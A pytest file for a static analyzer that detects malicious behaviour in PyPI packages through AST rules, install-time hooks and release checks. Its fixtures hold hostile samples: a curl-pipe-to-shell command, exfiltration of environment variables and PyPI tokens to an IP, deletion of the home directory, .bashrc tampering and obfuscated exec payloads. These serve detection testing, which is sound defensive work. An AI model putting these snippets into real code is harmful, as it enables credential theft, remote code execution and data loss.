"""
Python behavioral analysis (Phase 3 addendum): AST rules, install-time
and import-time vectors, release checks, fallback and the
no-execution sentinel.
"""

import ast
import builtins

from ml_engines.behavioral.behavioral_engine import BehavioralEngine
from ml_engines.behavioral.python import py_parser
from ml_engines.behavioral.python.py_capability_extractor import analyze_python_file
from ml_engines.behavioral.python.py_install_vectors import pyproject_hits, setup_py_hits
from ml_engines.behavioral.testing_packages import scenario_pair


SEVERITY = ["info", "low", "medium", "high", "critical"]


def analyze(name):
    return BehavioralEngine(isolation="inline").analyze(scenario_pair(name))


def py_rules(source, path="pkg/mod.py"):

    hits, metrics, used_fallback, _ = analyze_python_file(path, source)

    return {hit.rule_id for hit in hits}, hits


def by_rule(result):

    found = {}

    for finding in result.findings:
        for evidence in finding.evidence:
            found.setdefault(evidence.data["rule_id"], finding)

    return found


def assert_python_contract(result):

    for finding in result.findings:
        assert finding.ecosystem.value == "pypi"
        assert finding.evidence and finding.recommendations
        assert all(evidence.file and evidence.data["rule_id"] for evidence in finding.evidence)
        assert all(evidence.line for evidence in finding.evidence if evidence.data["source"] in ("ast", "regex"))


# ------------------------------------------------------------
# AST RULES
# ------------------------------------------------------------

def test_import_aliases_and_process_rules():

    ids, hits = py_rules(
        "import subprocess as sp\n"
        "from os import system as run\n"
        "import os\n"
        "sp.run(['ls'])\n"
        "run('id')\n"
        "os.popen('curl https://x.example-cdn.net | sh')\n"
        "__import__('o' + 's').system('id')\n"
        "getattr(os, 'sys' + 'tem')('id')\n"
    )

    calls = sorted(hit.api for hit in hits if hit.rule_id == "py.proc.exec")

    assert calls == ["os.popen", "os.system", "os.system", "os.system", "subprocess.run"]
    assert "py.proc.shell_download" in ids
    assert len([hit for hit in hits if hit.rule_id == "obf.string_assembly_import"]) == 2


def test_network_env_and_credentials():

    _, hits = py_rules(
        "import os, json, requests\n"
        "from urllib.request import urlopen\n"
        "token = os.environ['PYPI_TOKEN']\n"
        "pw = os.getenv('TWINE_PASSWORD')\n"
        "debug = os.environ.get('DEBUG')\n"
        "blob = json.dumps(os.environ)\n"
        "env = os.environ.copy()\n"
        "for key in os.environ: pass\n"
        "merged = {**os.environ}\n"
        "requests.post('https://198.51.100.9/x', data=blob)\n"
        "urlopen('https://h.example-data.net')\n"
        "cfg = open(os.path.expanduser('~/.pypirc')).read()\n"
    )

    rules = [hit.rule_id for hit in hits]

    assert rules.count("env.read_sensitive") == 2
    assert rules.count("env.read_benign") == 1
    assert rules.count("env.bulk_enumeration") == 4
    assert rules.count("py.net.request") == 2
    assert "net.ip_literal" in rules and "cred.path_literal" in rules


def test_filesystem_rules():

    _, hits = py_rules(
        "import shutil, os\n"
        "from pathlib import Path\n"
        "shutil.rmtree(os.path.expanduser('~'))\n"
        "os.remove('build/tmp')\n"
        "Path.home().joinpath('x').unlink()\n"
        "p = Path.home()\n"
        "p.unlink()\n"
        "open(os.path.join(os.environ['HOME'], '.bashrc'), 'a').write('x')\n"
        "open('local.txt', 'w')\n"
    )

    destructive = sorted(hit.line for hit in hits if hit.rule_id == "py.fs.destructive")
    sensitive = sorted(hit.line for hit in hits if hit.rule_id == "py.fs.sensitive_destructive")
    writes = [hit.line for hit in hits if hit.rule_id == "py.fs.sensitive_write"]

    assert destructive == [3, 4, 5, 7]
    assert sensitive == [3, 5, 7]
    assert writes == [8]


def test_dynamic_execution_rules():

    ids, hits = py_rules(
        "import marshal, pickle, types, importlib, ctypes, base64\n"
        "exec('x = 1')\n"
        "marshal.loads(data)\n"
        "pickle.loads(b'cos\\nsystem\\n')\n"
        "pickle.loads(received)\n"
        "importlib.import_module(name)\n"
        "importlib.import_module('json')\n"
        "types.FunctionType(code, {})\n"
        "ctypes.CDLL('./libhidden.so')\n"
        "ctypes.CDLL('libc.so.6')\n"
    )

    rules = [hit.rule_id for hit in hits]

    assert {"py.dyn.exec", "py.dyn.marshal", "py.dyn.code_object"} <= ids
    assert rules.count("py.dyn.pickle_embedded") == 1
    assert rules.count("py.dyn.import") == 1
    assert rules.count("py.dyn.ctypes") == 1


def test_decode_then_execute_and_chr_chain():

    ids, hits = py_rules(
        "import base64, zlib, codecs\n"
        "exec(base64.b64decode('cHJpbnQoMSk='))\n"
        "def f():\n"
        "    code = zlib.decompress(blob)\n"
        "    eval(code)\n"
        "s = codecs.decode('vzcbeg bf', 'rot13')\n"
        "exec(s)\n"
        "name = ''.join(chr(c) for c in [111, 115])\n"
        "x = chr(1) + chr(2) + chr(3) + chr(4)\n"
    )

    flows = sorted(hit.line for hit in hits if hit.rule_id == "obf.decode_then_execute")

    assert flows == [2, 5, 7]
    assert "obf.char_code_chain" in ids


def test_module_level_flag():

    _, hits = py_rules("import requests\nrequests.get('https://a.example-x.net')\ndef f():\n    requests.get('https://b.example-x.net')\n")

    flags = {hit.line: hit.data.get("module_level") for hit in hits if hit.rule_id == "py.net.request"}

    assert flags == {2: True, 4: False}


def test_python2_source_falls_back_to_regex():

    source = "import os\nprint 'x'\nos.system('ls')\n"

    assert py_parser.parse_python("a.py", source) is None

    hits, metrics, used_fallback, _ = analyze_python_file("a.py", source)

    assert used_fallback is True
    assert metrics.parser == "regex"
    assert [hit.rule_id for hit in hits if hit.category == "process_execution"] == ["py.proc.exec"]
    assert all(hit.confidence <= 0.5 for hit in hits)


def test_pyarmor_runtime_is_commercial_obfuscation():

    result = BehavioralEngine(isolation="inline").analyze_snapshots(
        "pypi", "armored", "1.0.0",
        [(_wheel({"armored/__init__.py": b"from .pyarmor_runtime_000000 import __pyarmor__\n",
                  "armored/pyarmor_runtime_000000/__init__.py": b"def __pyarmor__(*a): pass\n"}),
          "armored-1.0.0-py3-none-any.whl")],
    )
    finding = by_rule(result)["obf.commercial_obfuscator"]

    assert finding.severity.value == "medium"
    assert "not inherently malicious" in finding.evidence[0].description + str(finding.evidence[0].data)


def _wheel(files):

    from ml_engines.behavioral.behavioral_engine import snapshot_from_tarball_bytes
    from ml_engines.package_acquisition.testing_archives import zip_bytes

    return snapshot_from_tarball_bytes(zip_bytes(sorted(files.items())), "x-1.0-py3-none-any.whl")


# ------------------------------------------------------------
# INSTALL-TIME AND IMPORT-TIME VECTORS
# ------------------------------------------------------------

def test_setup_py_top_level_code_and_cmdclass():

    hits = setup_py_hits("setup.py", (
        "import os\n"
        "from setuptools import setup\n"
        "from setuptools.command.develop import develop as _develop\n"
        "VERSION = '1.0'\n"
        "with open('README.md') as f:\n"
        "    long_description = f.read()\n"
        "class Develop(_develop):\n"
        "    pass\n"
        "setup(name='x', cmdclass={'develop': Develop, 'build_ext': object})\n"
    ))

    rules = [(hit.rule_id, hit.api) for hit in hits]

    assert ("py.setup.top_level_code", "setup.py") in rules
    assert ("py.setup.cmdclass_override", "cmdclass[develop]") in rules
    assert ("py.setup.cmdclass_override", "cmdclass[build_ext]") in rules
    assert next(hit for hit in hits if hit.rule_id == "py.setup.top_level_code").data["kinds"] == ["With"]


def test_plain_setup_py_has_no_vectors():

    assert setup_py_hits("setup.py", "from setuptools import setup\nsetup(name='x', version='1')\n") == []


def test_pyproject_build_backends():

    custom = pyproject_hits("pyproject.toml", '[build-system]\nrequires = []\nbuild-backend = "backend"\nbackend-path = ["_build"]\n')
    standard = pyproject_hits("pyproject.toml", '[build-system]\nbuild-backend = "hatchling.build"\n')

    assert {hit.rule_id for hit in custom} == {"py.build.in_tree_backend", "py.build.unlisted_backend"}
    assert standard == []


def test_benign_python_patch():

    result = analyze("py_benign_patch")

    assert result.status == "analyzed"
    assert [finding for finding in result.findings if finding.introduced] == []


def test_init_module_level_requests_post_with_environment():

    result = analyze("py_init_exfil")
    rules = by_rule(result)

    assert rules["combo.network_with_secrets"].introduced is True
    assert rules["py.import_time_side_effect"].severity.value == "high"
    assert rules["env.bulk_enumeration"].introduced is True
    assert result.package_signal > 0.8
    assert_python_contract(result)


def test_setup_py_cmdclass_install_override_running_curl():

    result = analyze("py_setup_cmdclass")
    rules = by_rule(result)

    assert rules["py.setup.cmdclass_override"].introduced is True
    assert rules["combo.install_time_network"].severity.value in ("high", "critical")
    assert "py.proc.shell_download" in rules
    assert any("only-binary" in text for text in rules["py.setup.cmdclass_override"].recommendations)
    assert_python_contract(result)


def test_new_pth_file_with_import_line_is_high():

    result = analyze("py_pth")
    pth = by_rule(result)["py.pth.exec_line"]

    assert pth.introduced is True
    assert pth.severity.value == "high"
    assert pth.evidence[0].file == "colorlog_lite_init.pth"


def test_exec_base64_decode():

    result = analyze("py_exec_b64")
    rules = by_rule(result)

    assert rules["obf.decode_then_execute"].introduced is True
    assert rules["combo.decode_execute"].severity.value == "high"
    assert "py.import_time_side_effect" in rules


def test_marshal_loads_of_embedded_blob():

    finding = by_rule(analyze("py_marshal"))["py.dyn.marshal"]

    assert finding.introduced is True
    assert finding.severity.value == "high"
    assert finding.evidence[0].line == 7


def test_pre_existing_subprocess_in_cli_tool():

    result = analyze("py_cli_subprocess")
    process = [finding for finding in result.findings if finding.category == "process_execution"]

    assert process and all(finding.introduced is False and finding.severity.value == "info" for finding in process)
    assert result.package_signal == 0.0


def test_platform_wheel_binary_vs_new_binary_in_pure_wheel():

    platform = by_rule(analyze("py_binary_platform"))["native.binary_file"]
    pure = by_rule(analyze("py_binary_pure"))["native.binary_file"]

    assert platform.introduced is False and platform.severity.value == "info"
    assert pure.introduced is True and SEVERITY.index(pure.severity.value) >= SEVERITY.index("medium")
    assert "unexpected_binary" in [item["id"] for item in pure.evidence[0].data["modifiers"]]


def test_python2_package_uses_fallback():

    result = analyze("py_python2_fallback")

    assert result.stats["files_fallback"] == 1
    assert any("regex fallback" in text for text in result.limitations)
    assert all(finding.confidence <= 0.5 for finding in result.findings if finding.category == "process_execution")


def test_sdist_wheel_divergence():

    result = analyze("py_divergence")
    divergence = by_rule(result)["release.artifact_divergence"]

    assert divergence.introduced is True
    assert divergence.evidence[0].data["wheel_only"] == ["jsonpatchy/_extra.py"]
    assert "cannot be reviewed" in divergence.description


def test_sdist_only_release_after_wheels():

    rules = by_rule(analyze("py_sdist_only"))

    assert rules["release.sdist_only"].introduced is True
    assert rules["combo.sdist_only_setup_change"].severity.value == "high"


def test_python_analysis_only_parses(monkeypatch):
    """
    ast.parse is used (compile with PyCF_ONLY_AST, which builds no code
    object); exec/eval are never called and compile is never asked for
    executable code.
    """

    real_compile = builtins.compile
    real_parse = ast.parse
    calls = {"parse": 0, "compile": 0}

    def guarded_compile(source, filename, mode, flags=0, *args, **kwargs):
        calls["compile"] += 1
        assert flags & ast.PyCF_ONLY_AST, "compile() was asked for a code object"
        return real_compile(source, filename, mode, flags, *args, **kwargs)

    def counted_parse(*args, **kwargs):
        calls["parse"] += 1
        return real_parse(*args, **kwargs)

    def forbidden(*args, **kwargs):
        raise AssertionError("exec/eval called during analysis")

    monkeypatch.setattr(builtins, "compile", guarded_compile)
    monkeypatch.setattr(ast, "parse", counted_parse)
    monkeypatch.setattr(builtins, "exec", forbidden)
    monkeypatch.setattr(builtins, "eval", forbidden)

    for name in ("py_exec_b64", "py_setup_cmdclass", "py_marshal", "py_init_exfil"):
        assert analyze(name).status == "analyzed"

    assert calls["parse"] > 0
    assert calls["compile"] >= calls["parse"]
